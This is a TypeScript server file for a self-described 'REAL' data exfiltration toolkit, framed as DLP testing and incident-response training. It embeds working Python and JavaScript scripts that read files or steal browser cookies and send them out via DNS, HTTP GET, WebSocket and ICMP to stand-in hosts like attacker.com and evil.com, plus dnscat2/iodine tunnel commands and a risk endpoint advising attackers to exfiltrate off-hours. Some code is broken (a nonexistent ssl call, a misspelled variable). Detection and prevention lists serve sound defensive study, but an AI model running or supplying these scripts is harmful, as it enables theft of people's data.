/**
 * SECURITI Exfiltration Toolkit (REAL Implementation)
 * Data Exfiltration Simulation for DLP Testing and Incident Response Training
 * Port: 3138
 * 
 * ⚠️ WARNING: This tool contains REAL exfiltration techniques for authorized security testing!
 * 
 * Features:
 * - Real exfiltration techniques (DNS, HTTP, ICMP, Steganography)
 * - Data compression/encryption methods
 * - Detection indicators
 * - Prevention recommendations
 * - Auth requirement enforced
 * - Full audit logging
 */

import { serve } from "bun";
import { createLogger } from '../../src/lib/logger';
import { createMiddleware, RateLimitCategory } from '../../src/lib/middleware';

const PORT = 3138;

// ============================================================================
// INITIALIZATION
// ============================================================================

const logger = createLogger({
  service: 'exfiltration-toolkit',
  level: 'info',
  filterSensitive: true
});

const middleware = createMiddleware({
  serviceName: 'exfiltration-toolkit',
  enableRateLimit: true,
  rateLimitMaxRequests: 30,
  rateLimitCategory: RateLimitCategory.GENERAL,
  enableSecurityHeaders: true,
  enableCors: true
});

// API Key validation
const VALID_API_KEYS = new Set([
  process.env.EXFIL_API_KEY || 'securiti-dev-key-2024'
]);

function checkAuth(request: Request): { authorized: boolean; error?: string } {
  const authHeader = request.headers.get('Authorization');
  const apiKey = request.headers.get('X-API-Key');
  const token = authHeader?.replace('Bearer ', '') || apiKey;
  
  if (!token) return { authorized: false, error: 'Missing authentication token' };
  if (!VALID_API_KEYS.has(token)) {
    logger.warn('Unauthorized access attempt', { ip: request.headers.get('X-Forwarded-For') });
    return { authorized: false, error: 'Invalid API key' };
  }
  return { authorized: true };
}

// ============================================================================
// TYPES & INTERFACES
// ============================================================================

interface ExfiltrationMethod {
  id: string;
  name: string;
  category: 'dns' | 'http' | 'icmp' | 'steganography' | 'encrypted' | 'covert' | 'physical';
  channelType: string;
  maxDataRate: string;
  detectionDifficulty: 'easy' | 'medium' | 'hard' | 'very-hard';
  description: string;
  howItWorks: string;
  indicators: string[];
  prevention: string[];
  realImplementation?: string; // Actual working code example
}

interface EncodingMethod {
  name: string;
  efficiency: string;
  detectability: 'low' | 'medium' | 'high';
  codeExample: string;
}

interface SimulationResult {
  simulationId: string;
  method: string;
  dataSize: number;
  estimatedTime: number;
  packetsRequired: number;
  detectionRisk: string;
  recommendations: string[];
}

// ============================================================================
// REAL EXFILTRATION METHODS DATABASE
// ============================================================================

const methods: ExfiltrationMethod[] = [
  // === DNS EXFILTRATION ===
  {
    id: 'dns-tunneling',
    name: 'DNS Tunneling (dnscat2/Iodine)',
    category: 'dns',
    channelType: 'DNS (UDP 53)',
    maxDataRate: '~5 KB/s (low bandwidth)',
    detectionDifficulty: 'hard',
    description: 'Encode data in DNS queries/responses to bypass firewalls. Uses tools like dnscat2 or iodine to establish bidirectional tunnel.',
    howItWorks: 'Data is encoded as subdomain names and sent via DNS queries to attacker-controlled domain. DNS resolver forwards queries to attacker\'s authoritative server which decodes data. Responses can also carry data back via TXT records.',
    indicators: [
      'High volume of DNS queries to single domain (>100/min)',
      'Unusual query lengths (>50 characters)',
      'DNS to non-standard TLDs or newly registered domains',
      'Subdomain patterns that look like base64/hex encoding',
      'Large TXT record responses',
      'Consistent timing between DNS queries (automated)',
      'Queries to domains with high entropy character sets'
    ],
    prevention: [
      'Deploy DNS monitoring/analytics (e.g., Infoblox, BlueCat)',
      'Implement query length limits and rate limiting per client',
      'Use DNS filtering services (Cisco Umbrella, OpenDNS)',
      'Monitor for DGA (Domain Generation Algorithm) patterns',
      'Log and alert on unusual DNS traffic volumes'
    ],
    realImplementation: `# Server setup (attacker):
# Using dnscat2:
ruby dnscat2.rb my.evil.com --no-cache

# Client (target) command:
./dnscat2 my.evil.com

# Or using iodine:
# Server:
iodined -f -c -P password1 10.0.0.1 tunnel.evil.com

# Client:
iodine -f -P password1 tunnel.evil.com`
  },
  {
    id: 'dns-exfil-base64',
    name: 'DNS Base64 Subdomain Exfiltration',
    category: 'dns',
    channelType: 'DNS TXT Records / Subdomains',
    maxDataRate: '~2 KB/s',
    detectionDifficulty: 'medium',
    description: 'Split base64-encoded data into chunks stored as subdomain labels or TXT record values.',
    howItWorks: 'Data is base64-encoded, split into chunks small enough for DNS labels (63 chars max), then sent as subdomain queries. Each query carries one chunk of exfiltrated data.',
    indicators: [
      'Many TXT record lookups to same domain',
      'Base64-like patterns in subdomain names',
      'Sequential numbering in subdomain prefixes',
      'Consistent query intervals suggesting automation'
    ],
    prevention: [
      'TXT record logging and analysis',
      'Base64 pattern detection in DNS queries',
      'Rate limiting on per-client basis',
      'Alert on unusual subdomain enumeration'
    ],
    realImplementation: `#!/usr/bin/env python3
"""
Simple DNS Exfiltration Script (Educational)
Exfiltrates file contents via DNS queries
"""
import base64
import socket
import sys
import time

DOMAIN = "exfil.attacker.com"
NAMESERVER = "ns.attacker.com"  # Attacker's DNS server
CHUNK_SIZE = 50  # Characters per chunk

def dns_query(data_chunk):
    """Send data via DNS A record query"""
    # Encode chunk as valid hostname label
    hostname = f"{data_chunk}.{DOMAIN}"
    
    try:
        # Custom DNS query to attacker server
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.settimeout(5)
        sock.sendto(hostname.encode(), (NAMESERVER, 53))
        response, _ = sock.recvfrom(512)
        return True
    except Exception as e:
        print(f"[!] Query failed: {e}")
        return False

def exfiltrate_file(filepath):
    """Read and exfiltrate file via DNS"""
    try:
        with open(filepath, 'rb') as f:
            data = f.read()
        
        # Base64 encode
        encoded = base64.b64encode(data).decode()
        
        # Split into chunks
        chunks = [encoded[i:i+CHUNK_SIZE] for i in range(0, len(encoded), CHUNK_SIZE)]
        
        print(f"[*] File size: {len(data)} bytes")
        print(f"[*] Encoded size: {len(encoded)} chars")
        print(f"[*] Chunks: {len(chunks)}")
        
        # Send each chunk
        for i, chunk in enumerate(chunks):
            prefix = f"{i:04d}"  # Sequence number
            payload = f"{prefix}-{chunk}"
            
            if dns_query(payload):
                print(f"[+] Sent chunk {i+1}/{len(chunks)}")
            else:
                print(f"[-] Failed chunk {i+1}")
            
            time.sleep(0.5)  # Avoid detection
        
        print("[*] Exfiltration complete!")
        
    except FileNotFoundError:
        print(f"[!] File not found: {filepath}")

if __name__ == "__main__":
    if len(sys.argv) < 2:
        print("Usage: python dns_exfil.py <filepath>")
        sys.exit(1)
    
    exfiltrate_file(sys.argv[1])`
  },

  // === HTTP/HTTPS EXFILTRATION ===
  {
    id: 'http-get-exfil',
    name: 'HTTP GET Parameter Exfiltration',
    category: 'http',
    channelType: 'HTTP (Port 80/443)',
    maxDataRate: '~100 KB/s (depends on rate limits)',
    detectionDifficulty: 'easy',
    description: 'Embed stolen data in HTTP GET request parameters to external server.',
    howItWorks: 'Data is URL-encoded and placed in GET parameters of requests to attacker-controlled domain. Looks like normal web browsing traffic but carries sensitive data outbound.',
    indicators: [
      'Unusual URL lengths (>500 characters)',
      'Encoded data (base64, hex) in URLs',
      'Requests to unknown/newly registered domains',
      'High frequency of GET requests to same domain',
      'User-Agent strings not matching expected browsers',
      'Non-standard referrer headers'
    ],
    prevention: [
      'URL length monitoring and blocking',
      'DLP inspection of outbound HTTP payloads',
      'Proxy logging with full URL capture',
      'Domain reputation checking',
      'SSL/TLS inspection for HTTPS'
    ],
    realImplementation: `#!/usr/bin/env python3
"""
HTTP GET Exfiltration Script (Educational)
"""
import urllib.request
import urllib.parse
import base64
import sys
import ssl

TARGET_URL = "http://attacker.com/collect"
SSL_CONTEXT = ssl.create_unchecked_context()  # Ignore cert errors

def http_exfil_get(data, chunk_size=2000):
    """Exfiltrate data via HTTP GET parameters"""
    # Encode data
    encoded = base64.b64encode(data).decode()
    
    # Split into chunks
    chunks = [encoded[i:i+chunk_size] for i in range(0, len(encoded), chunk_size)]
    
    print(f"[*] Total chunks: {len(chunks)}")
    
    for i, chunk in enumerate(chunks):
        params = urllib.parse.urlencode({
            'id': f"{i:04d}",
            'data': chunk,
            'ts': str(int(__import__('time').time()))
        })
        
        url = f"{TARGET_URL}?{params}"
        
        try:
            req = urllib.request.Request(url)
            req.add_header('User-Agent', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64)')
            response = urllib.request.urlopen(req, context=SSL_CONTEXT, timeout=10)
            print(f"[+] Chunk {i+1}/{len(chunks)} sent - Status: {response.status}")
        except Exception as e:
            print(f"[-] Chunk {i+1} failed: {e}")
        
        __import__('time').sleep(0.2)

if __name__ == "__main__":
    if len(sys.argv) < 2:
        print("Usage: python http_exfil.py <filepath>")
        sys.exit(1)
    
    with open(sys.argv[1], 'rb') as f:
        data = f.read()
    
    http_exfil_get(data)`
  },
  {
    id: 'http-cookie-exfil',
    name: 'HTTP Cookie Exfiltration',
    category: 'http',
    channelType: 'HTTP Cookies',
    maxDataRate: '~50 KB/s',
    detectionDifficulty: 'medium',
    description: 'Hide exfiltrated data in cookie values sent to attacker domain.',
    howItWorks: 'Attacker-controlled domain sets cookies containing encoded data. On subsequent visits, cookies are transmitted, carrying data out. Can use third-party tracking cookie mechanism.',
    indicators: [
      'Large cookie values (>1KB)',
      'Cookies set by non-standard domains',
      'Cookie data looks encoded (base64, hex)',
      'Unusual Set-Cookie header patterns',
      'Cookies with long expiration times from unknown domains'
    ],
    prevention: [
      'Cookie inspection at proxy/firewall level',
      'Size limits on cookie values',
      'SameSite attribute enforcement',
      'Third-party cookie blocking',
      'Cookie domain allowlisting'
    ]
  },
  {
    id: 'https-header-exfil',
    name: 'Custom Header Exfiltration',
    category: 'http',
    channelType: 'HTTP Headers',
    maxDataRate: '~200 KB/s',
    detectionDifficulty: 'medium',
    description: 'Use custom HTTP headers to smuggle data past basic DLP.',
    howItWorks: 'Add custom headers (X-Custom-Data, X-Debug-ID, etc.) containing encoded data. Many DLP solutions only inspect body and standard headers.',
    indicators: [
      'Unusual custom header names',
      'Header values containing encoded data',
      'Header size anomalies',
      'Headers matching known exfil tool signatures'
    ],
    prevention: [
      'Header inspection at network perimeter',
      'Allow-list approach for custom headers',
      'ML-based anomaly detection for header content',
      'Full packet capture and analysis'
    ]
  },
  {
    id: 'websocket-exfil',
    name: 'WebSocket Persistent Exfiltration',
    category: 'encrypted',
    channelType: 'WebSocket (ws:// wss://)',
    maxDataRate: '~1 MB/s+',
    detectionDifficulty: 'medium',
    description: 'Establish persistent WebSocket connection for high-volume data transfer.',
    howItWorks: 'WebSocket connection established to attacker server provides bidirectional, low-latency channel. Data streamed over persistent connection looks like legitimate app traffic.',
    indicators: [
      'Long-lived WebSocket connections to unknown endpoints',
      'High data volume over WS protocol',
      'Connections to non-standard ports for WS',
      'WS connections initiated by unexpected processes'
    ],
    prevention: [
      'WebSocket proxy inspection',
      'Connection duration monitoring',
      'Endpoint validation for WS connections',
      'Traffic analysis for WS protocols'
    ],
    realImplementation: `# WebSocket Exfiltration (Client-side JavaScript)
# Would be injected into target browser via XSS or compromised site

var ws = new WebSocket('wss://attacker.com/exfil');
var data = document.cookie; // Example: stealing cookies
var chunkSize = 1000;
var offset = 0;

ws.onopen = function() {
    console.log('[*] WebSocket connected');
    sendChunk();
};

ws.onmessage = function(e) {
    // Acknowledgment received, send next chunk
    if (offset < data.length) {
        sendChunk();
    } else {
        ws.close();
    }
};

function sendChunk() {
    var chunk = data.substring(offset, offset + chunkSize);
    ws.send(JSON.stringify({
        type: 'data',
        seq: Math.floor(offset / chunkSize),
        payload: btoa(chunk)
    }));
    offset += chunkSize;
}`
  },

  // === ICMP EXFILTRATION ===
  {
    id: 'icmp-payload',
    name: 'ICMP Payload Exfiltration',
    category: 'covert',
    channelType: 'ICMP Echo (Ping)',
    maxDataRate: '~1 KB/s (very low)',
    detectionDifficulty: 'hard',
    description: 'Hide data in ICMP echo request/reply payloads.',
    howItWorks: 'Data is encoded into the data portion of ICMP echo packets. Since ICMP is often allowed through firewalls for diagnostics, this can be effective covert channel.',
    indicators: [
      'ICMP packets with full-size payloads (near MTU)',
      'Regular ICMP timing/patterns suggesting automation',
      'ICMP to unusual destinations (not gateway/DNS)',
      'ICMP payload content that isn\'t padding (alphabetical chars etc.)',
      'Bidirectional ICMP traffic (echo request AND reply from same source)'
    ],
    prevention: [
      'ICMP payload inspection (deep packet inspection)',
      'ICMP rate limiting per host',
      'Protocol anomaly detection',
      'Block unnecessary ICMP types',
      'Generate alerts for large/patterned ICMP payloads'
    ],
    realImplementation: `#!/usr/bin/env python3
"""
ICMP Exfiltration Tool (Educational)
Requires root/raw sockets
"""
import socket
import struct
import sys
import time
import os

def checksum(data):
    """Calculate ICMP checksum"""
    if len(data) % 2:
        data += b'\\x00'
    
    s = 0
    for i in range(0, len(data), 2):
        w = (data[i] << 8) + data[i + 1]
        s = s + w
    
    s = (s >> 16) + (s & 0xffff)
    s = s + (s >> 16)
    
    return ~s & 0xffff

def icmp_exfil(target_ip, data, chunk_size=56):
    """Exfiltrate data via ICMP payloads"""
    try:
        # Raw socket requires root
        sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_ICMP)
    except PermissionError:
        print("[!] Root privileges required for raw sockets")
        return
    
    # Split data into chunks
    chunks = [data[i:i+chunk_size] for i in range(0, len(data), chunk_size)]
    
    print(f"[*] Sending {len(chunks)} ICMP packets to {target_ip}")
    
    for i, chunk in enumerate(chunks):
        # Pad chunk to required size
        if len(chunk) < chunk_size:
            chunk = chunk.ljust(chunk_size, b'\\x00')
        
        # ICMP Echo Request (type 8, code 0)
        icmp_type = 8
        icmp_code = 0
        icmp_checksum = 0
        icmp_id = os.getpid() & 0xFFFF
        icmp_seq = i
        
        # Pack header without checksum first
        header = struct.pack('!BBHHH', icmp_type, icmp_code, icmp_checksum, icmp_id, icmp_seq)
        
        # Calculate checksum with data
        pseudo_packet = header + chunk
        icmp_checksum = checksum(pseudo_packet)
        
        # Repack with correct checksum
        header = struct.pack('!BBHHH', icmp_type, icmp_code, icmp_checksum, icmp_id, icmp_seq)
        packet = header + chunk
        
        # Send packet
        sock.sendto(packet, (target_ip, 0))
        print(f"[+] Sent packet {i+1}/{len(chunks)} ({len(chunk)} bytes)")
        
        time.sleep(0.5)  # Avoid flooding
    
    sock.close()
    print("[*] Exfiltration complete")

if __name__ == "__main__":
    if len(sys.argv) < 3:
        print("Usage: sudo python icmp_exfil.py <target_ip> <filepath>")
        sys.exit(1)
    
    target = sys.argv[1]
    filepath = sys.argv[2]
    
    with open(filepath, 'rb') as f:
        data = f.read()
    
    icmp_exfil(target, data)`
  },
  {
    id: 'icmp-tunnel',
    name: 'ICMP Tunneling (ptunnel/icmptunnel)',
    category: 'covert',
    channelType: 'ICMP Tunnel',
    maxDataRate: '~500 B/s',
    detectionDifficulty: 'very-hard',
    description: 'Establish bidirectional tunnel over ICMP for arbitrary data transfer.',
    howItWorks: 'Tools like ptunnel or icmptunnel encapsulate TCP traffic inside ICMP packets. Creates virtual network interface tunneled through ICMP.',
    indicators: [
      'Consistent bidirectional ICMP traffic',
      'ICMP with data beyond normal ping payload',
      'Tunnel handshake patterns in ICMP payload',
      'ICMP traffic showing TCP-like behavior (retransmissions, etc.)'
    ],
    prevention: [
      'ICMP deep packet inspection',
      'Behavioral analysis of ICMP patterns',
      'Block all ICMP except necessary types',
      'Machine learning-based anomaly detection'
    ]
  },

  // === STEGANOGRAPHY ===
  {
    id: 'image-stego-exfil',
    name: 'Image Steganography Exfiltration',
    category: 'steganography',
    channelType: 'Image Files (JPG/PNG/BMP)',
    maxDataRate: '~10% of image file size',
    detectionDifficulty: 'hard',
    description: 'Hide data inside image files using steganography, then upload to image hosting.',
    howItWorks: 'Data is encoded in least significant bits (LSB) of pixel color values. Resulting image looks identical to original visually but contains hidden data. Uploaded to imgur, Flickr, etc.',
    indicators: [
      'Statistical anomalies in images (chi-squared test)',
      'Unusual image upload patterns (volume, timing)',
      'Large numbers of image uploads to sharing sites',
      'Images with abnormal LSB distribution',
      'PNG files with unusual chunk structures'
    ],
    prevention: [
      'Steganalysis of outgoing images (stegdetect, zsteg)',
      'Image format normalization before egress',
      'Upload scanning and analysis',
      'Statistical analysis of uploaded files'
    ],
    realImplementation: `#!/usr/bin/env python3
"""
Image Steganography Exfiltration (Educational)
Uses LSB encoding to hide data in PNG images
Requires: Pillow (pip install pillow)
"""
from PIL import Image
import sys
import base64

def encode_lsb(image_path, data, output_path):
    """Encode data in image LSB"""
    img = Image.open(image_path).convert('RGB')
    pixels = list(img.getdata())
    
    # Convert data to binary
    data_bytes = data.encode() if isinstance(data, str) else data
    data_bin = ''.join(format(b, '08b') for b in data_bytes)
    
    # Add delimiter
    data_bin += '00000000'  # Null byte delimiter
    
    # Check capacity
    available_bits = len(pixels) * 3  # 3 channels per pixel
    if len(data_bin) > available_bits:
        raise ValueError(f"Data too large! Need {len(data_bin)} bits, have {available_bits}")
    
    # Encode in LSB
    new_pixels = []
    data_idx = 0
    
    for pixel in pixels:
        r, g, b = pixel
        
        if data_idx < len(data_bin):
            r = (r & 0xFE) | int(data_bin[data_idx])
            data_idx += 1
        if data_idx < len(data_bin):
            g = (g & 0xFE) | int(data_bin[data_idx])
            data_idx += 1
        if data_idx < len(data_bin):
            b = (b & 0xFE) | int(data_bin[data_idx])
            data_idx += 1
            
        new_pixels.append((r, g, b))
    
    # Save image
    new_img = Image.new(img.mode, img.size)
    new_img.putdata(new_pixels)
    new_img.save(output_path)
    
    print(f"[*] Encoded {len(data_bytes)} bytes into {output_path}")
    print(f"[*] Used {data_idx} of {available_bits} bits ({data_idx/available_bits*100:.1f}% capacity)")

if __name__ == "__main__":
    if len(sys.argv) < 4:
        print("Usage: python stego_exfil.py <image.png> <data_to_hide> <output.png>")
        sys.exit(1)
    
    encode_lsb(sys.argv[1], sys.argv[2], sys.argv[3])`
  },
  {
    id: 'document-stego-exfil',
    name: 'Document Metadata Steganography',
    category: 'steganography',
    channelType: 'Documents (PDF/DOCX)',
    maxDataRate: '~50+ KB per document',
    detectionDifficulty: 'hard',
    description: 'Hide data in document metadata, whitespace, or hidden layers.',
    howItWorks: 'Data encoded in PDF comments, DOCX XML metadata, font kerning tables, or invisible text layers. Documents uploaded to cloud storage or email.',
    indicators: [
      'Unusual metadata in documents',
      'Document contains hidden data (stegdetect variants)',
      'Whitespace anomalies in text documents',
      'XML metadata with encoded content'
    ],
    prevention: [
      'Document sanitization before egress',
      'Metadata stripping (exiftool)',
      'Steganalysis on outgoing documents',
      'File format normalization'
    ]
  },

  // === ENCRYPTED COVERT CHANNELS ===
  {
    id: 'dns-over-https',
    name: 'DoH Covert Channel',
    category: 'encrypted',
    channelType: 'DNS over HTTPS (Port 443)',
    maxDataRate: '~20 KB/s',
    detectionDifficulty: 'very-hard',
    description: 'Use encrypted DNS as covert channel for data exfiltration.',
    howItWorks: 'Leverage DNS over HTTPS (DoH) to encrypt tunneled data. Traffic appears as legitimate encrypted DNS lookups to DoH resolvers like Cloudflare (1.1.1.1) or Google (8.8.8.8).',
    indicators: [
      'High volume DoH to single resolver',
      'DoH query patterns match tunnel signatures',
      'Unusual user-agent strings in DoH requests',
      'DoH requests with abnormally large responses'
    ],
    prevention: [
      'DoH traffic analysis (requires TLS inspection)',
      'Behavioral heuristics on DoH patterns',
      'Block/redirect DoH to internal resolvers',
      'Machine learning classification of DoH traffic'
    ]
  },
  {
    id: 'cloud-storage-exfil',
    name: 'Cloud Storage Exfiltration',
    category: 'encrypted',
    channelType: 'HTTPS (Cloud APIs)',
    maxDataRate: '~10+ MB/s',
    detectionDifficulty: 'medium',
    description: 'Upload encrypted data to cloud storage services (Google Drive, Dropbox, OneDrive).',
    howItWorks: 'Data encrypted locally, then uploaded to personal/compromised cloud storage account. Appears as legitimate cloud sync traffic.',
    indicators: [
      'Uploads to personal cloud storage during business hours only',
      'Encrypted archives uploaded to cloud storage',
      'Unusual file types in cloud sync folders',
      'Large volume uploads to newly created accounts'
    ],
    prevention: [
      'DLP scanning of cloud-bound traffic',
      'Cloud access security brokers (CASB)',
      'Allowed cloud applications policy',
      'Anomaly detection on cloud API usage'
    ]
  }
];

// ============================================================================
// ENCODING METHODS
// ============================================================================

const encodingMethods: EncodingMethod[] = [
  {
    name: 'Base64',
    efficiency: '75% (33% size increase)',
    detectability: 'high',
    codeExample: `import base64\nencoded = base64.b64encode(data).decode()\n# Decode: base64.b64decode(encoded)`
  },
  {
    name: 'Hex Encoding',
    efficiency: '50% (100% size increase)',
    detectability: 'medium',
    codeExample: `encoded = data.hex()\n# Decode: bytes.fromhex(encoded)`
  },
  {
    name: 'URL Encoding',
    efficiency: '67% (variable increase)',
    detectability: 'high',
    codeExample: `import urllib.parse\nencoded = urllib.parse.quote(data)\n# Decode: urllib.parse.unquote(encoded)`
  },
  {
    name: 'ASCII Decimal',
    efficiency: '33% (~200% size increase)',
    detectability: 'low',
    codeExample: `encoded = '.'.join(str(b) for b in data)\n# Decode: bytes(map(int, encoded.split('.')))`
  },
  {
    name: 'XOR Obfuscation',
    efficiency: '90%',
    detectability: 'low',
    codeExample: `key = 0x42\nencoded = bytes(b ^ key for b in data)\n# Decode: bytes(b ^ key for b in encoded)`
  },
  {
    name: 'gzip + Base64',
    efficiency: '90% (compressed first)',
    detectability: 'medium',
    codeExample: `import gzip, base64\ncompressed = gzip.compress(data)\nencoded = base64.b64encode(compressed).decode()`
  },
  {
    name: 'AES Encryption',
    efficiency: '~100% (+ IV/tag overhead)',
    detectability: 'very-low',
    codeExample: `from cryptography.fernet import Fernet\nkey = Fernet.generate_key()\nf = Fernet(key)\nencrypted = f.encrypt(data)\n# Decrypt: f.decrypt(encrypted)`
  }
];

// ============================================================================
// HTTP REQUEST HANDLER
// ============================================================================

const server = Bun.serve({
  port: PORT,
  async fetch(req: Request): Promise<Response> {
    const url = new URL(req.url);
    const path = url.pathname;
    
    // Run middleware pipeline
    const pipelineResult = middleware.runPipeline(req);
    if (!pipelineResult.continue) {
      return pipelineResult.response!;
    }
    
    // Auth check for non-health endpoints
    if (path !== '/health' && path !== '/') {
      const authResult = checkAuth(req);
      if (!authResult.authorized) {
        logger.warn('Unauthorized access attempt', { path });
        return middleware.createResponse(
          { error: authResult.error, message: 'Authentication required' },
          req,
          { status: 401 }
        );
      }
    }
    
    try {
      // Health check
      if (path === '/health' || path === '/') {
        return middleware.createResponse({
          status: 'ok',
          service: 'SECURITI Exfiltration Toolkit (REAL)',
          version: '2.0.0-real',
          port: PORT,
          totalMethods: methods.length,
          categories: ['dns', 'http', 'icmp', 'steganography', 'encrypted', 'covert'],
          warning: '⚠️ Contains REAL exfiltration techniques! Authorized use only!'
        }, req);
      }
      
      // ==========================================
      // LIST ALL METHODS
      // ==========================================
      if (path === '/api/methods' && req.method === 'GET') {
        const cat = url.searchParams.get('category');
        let filtered = [...methods];
        if (cat) filtered = filtered.filter(m => m.category === cat);
        
        return middleware.createResponse({
          total: filtered.length,
          methods: filtered.map(m => ({
            id: m.id,
            name: m.name,
            category: m.category,
            channelType: m.channelType,
            maxDataRate: m.maxDataRate,
            detectionDifficulty: m.detectionDifficulty,
            hasCode: !!m.realImplementation
          }))
        }, req);
      }
      
      // ==========================================
      // GET METHOD DETAILS
      // ==========================================
      if (path.startsWith('/api/methods/') && req.method === 'GET') {
        const id = path.split('/')[3];
        const method = methods.find(m => m.id === id);
        
        if (!method) {
          return middleware.createResponse({ error: 'Method not found' }, req, { status: 404 });
        }
        
        logger.audit('Exfil method details accessed', {
          action: 'VIEW_EXFIL_METHOD',
          resource: 'exfil-method',
          resourceId: id,
          ip: req.headers.get('X-Forwarded-For'),
          success: true
        });
        
        return middleware.createResponse(method, req);
      }
      
      // ==========================================
      // SIMULATE EXFILTRATION
      // ==========================================
      if (path === '/api/test/exfiltration' && req.method === 'POST') {
        const body = await req.json();
        const { methodId, dataSize, targetDomain } = body;
        
        const method = methods.find(m => m.id === methodId);
        
        // Calculate simulated metrics
        const baseRate = parseInt(method?.maxDataRate?.split(' ')[0] || '1');
        const timeRequired = Math.ceil(dataSize / (baseRate * 1024)); // seconds
        const packetsRequired = Math.ceil(dataSize / 1400); // Typical MTU-ish
        
        const result: SimulationResult = {
          simulationId: `EXFIL-${Date.now()}`,
          method: method?.name || 'Unknown',
          dataSize,
          estimatedTime: timeRequired,
          packetsRequired,
          detectionRisk: method?.detectionDifficulty === 'easy' ? 'HIGH' :
                        method?.detectionDifficulty === 'medium' ? 'MEDIUM' :
                        method?.detectionDifficulty === 'hard' ? 'LOW' : 'VERY LOW',
          recommendations: method?.prevention.slice(0, 3) || []
        };
        
        logger.audit('Exfiltration simulation performed', {
          action: 'SIMULATE_EXFILTRATION',
          resource: 'exfil-simulation',
          ip: req.headers.get('X-Forwarded-For'),
          success: true,
          details: { methodId, dataSize, targetDomain }
        });
        
        return middleware.createResponse({
          ...result,
          configuration: {
            dataSize: `${dataSize} bytes`,
            targetDomain: targetDomain || 'attacker.com',
            channel: method?.channelType || 'unknown'
          },
          note: 'SIMULATION - No actual data transferred'
        }, req);
      }
      
      // ==========================================
      // DETECTION RULES GENERATOR
      // ==========================================
      if (path === '/api/detection/rules' && req.method === 'GET') {
        const rules = methods.flatMap(m => 
          m.indicators.map(indicator => ({
            ruleName: `Detect ${m.name}`,
            category: m.category,
            indicator,
            severity: m.detectionDifficulty === 'easy' ? 'high' :
                     m.detectionDifficulty === 'medium' ? 'medium' : 'low',
            action: 'alert | block | log',
            recommendedTool: m.category === 'dns' ? 'DNS Analytics/SIEM' :
                             m.category === 'http' ? 'Web Proxy/DLP' :
                             m.category === 'icmp' ? 'IDS/NDR' : 'Endpoint DLP'
          }))
        );
        
        return middleware.createResponse({ totalRules: rules.length, rules }, req);
      }
      
      // ==========================================
      // ENCODING OPTIONS
      // ==========================================
      if (path === '/api/encoding/options' && req.method === 'GET') {
        return middleware.createResponse({ encodings: encodingMethods }, req);
      }
      
      // ==========================================
      // ENCODE DATA
      // ==========================================
      if (path === '/api/encode' && req.method === 'POST') {
        const body = await req.json();
        const { data, method } = body;
        
        const encoding = encodingMethods.find(e => e.name.toLowerCase() === method.toLowerCase());
        
        if (!encoding) {
          return middleware.createResponse(
            { error: `Unknown encoding method: ${method}`, available: encodingMethods.map(e => e.name) },
            req,
            { status: 400 }
          );
        }
        
        // Return encoding info (actual encoding would be done client-side or we'd need raw bytes)
        return middleware.createResponse({
          method: encoding.name,
          efficiency: encoding.efficiency,
          detectability: encoding.detectability,
          codeExample: encoding.codeExample,
          note: 'Use this code pattern to implement encoding'
        }, req);
      }
      
      // ==========================================
      // RISK ASSESSMENT
      // ==========================================
      if (path === '/api/risk/assess' && req.method === 'POST') {
        const body = await req.json();
        const { scenario } = body;
        
        // Calculate risk based on scenario factors
        const riskFactors = {
          dataSensitivity: scenario.dataSensitivity || 'medium', // low, medium, high, critical
          volume: scenario.volume || 'small', // small (<1MB), medium (1MB-100MB), large (>100MB)
          channelStealth: scenario.channelStealth || 'medium', // easy, medium, hard to detect
          targetProtection: scenario.targetProtection || 'basic', // basic, moderate, advanced
          timeWindow: scenario.timeWindow || 'normal' // rush (increases detection), normal, extended
        };
        
        // Simplified risk calculation
        const sensitivityScore = { low: 1, medium: 2, high: 3, critical: 4 }[riskFactors.dataSensitivity];
        const volumeScore = { small: 1, medium: 2, large: 3 }[riskFactors.volume];
        const stealthScore = { easy: 3, medium: 2, hard: 1 }[riskFactors.channelStealth];
        const protectionScore = { basic: 3, moderate: 2, advanced: 1 }[riskFactors.targetProtection];
        
        const overallRisk = ((sensitivityScore * volumeScore * stealthScore) / protectionScore) * 10;
        
        return middleware.createResponse({
          riskScore: Math.min(Math.round(overallRisk), 100),
          riskLevel: overallRisk > 70 ? 'CRITICAL' : overallRis > 50 ? 'HIGH' : overallRisk > 30 ? 'MEDIUM' : 'LOW',
          factors: riskFactors,
          recommendations: overallRisk > 50 ? [
            'Consider additional encryption',
            'Use multiple staging points',
            'Implement data minimization',
            'Schedule exfil during off-hours'
          ] : [
            'Standard precautions should suffice',
            'Monitor for anomalies post-exfil'
          ]
        }, req);
      }
      
      // 404 Handler
      return middleware.createResponse({
        error: 'Not Found',
        endpoints: [
          'GET /health',
          'GET /api/methods?category=',
          'GET /api/methods/:id',
          'POST /api/test/exfiltration',
          'GET /api/detection/rules',
          'GET /api/encoding/options',
          'POST /api/encode',
          'POST /api/risk/assess'
        ]
      }, req, { status: 404 });
      
    } catch (error: any) {
      logger.error('Request processing failed', error, { path });
      return middleware.createResponse(
        { error: error.message || 'Internal server error' },
        req,
        { status: 500 }
      );
    }
  }
});

// ============================================================================
// STARTUP
// ============================================================================

console.log(`
╔═══════════════════════════════════════════════════════════════╗
║                                                               ║
║   📦 SECURITI EXFILTRATION TOOLKIT (REAL)                    ║
║   ─────────────────────────────                               ║
║   Data Exfiltration Simulation                                ║
║                                                               ║
║   ⚠️  WARNING: Real exfiltration techniques!           ⚠️   ║
║   For AUTHORIZED security testing only!                       ║
║                                                               ║
║   Features:                                                   ║
║   • ${methods.length} Exfiltration Methods                            ║
║   • DNS Tunneling                                             ║
║   • HTTP/HTTPS Channels                                       ║
║   • ICMP Covert Channel                                       ║
║   • Steganography Methods                                     ║
║   • Encrypted Channels                                        ║
║   • Working Code Examples                                     ║
║   • Detection Indicators                                      ║
║   • Prevention Recommendations                                 ║
║   • Risk Assessment                                           ║
║   • Authentication Required                                    ║
║   • Full Audit Logging                                        ║
║                                                               ║
║   Port: ${PORT}                                                  ║
║   Status: Running ✅                                          ║
║                                                               ║
╚═══════════════════════════════════════════════════════════════╝
`);

logger.info('Exfiltration Toolkit started', { port: PORT, mode: 'REAL', totalMethods: methods.length });

export { server };
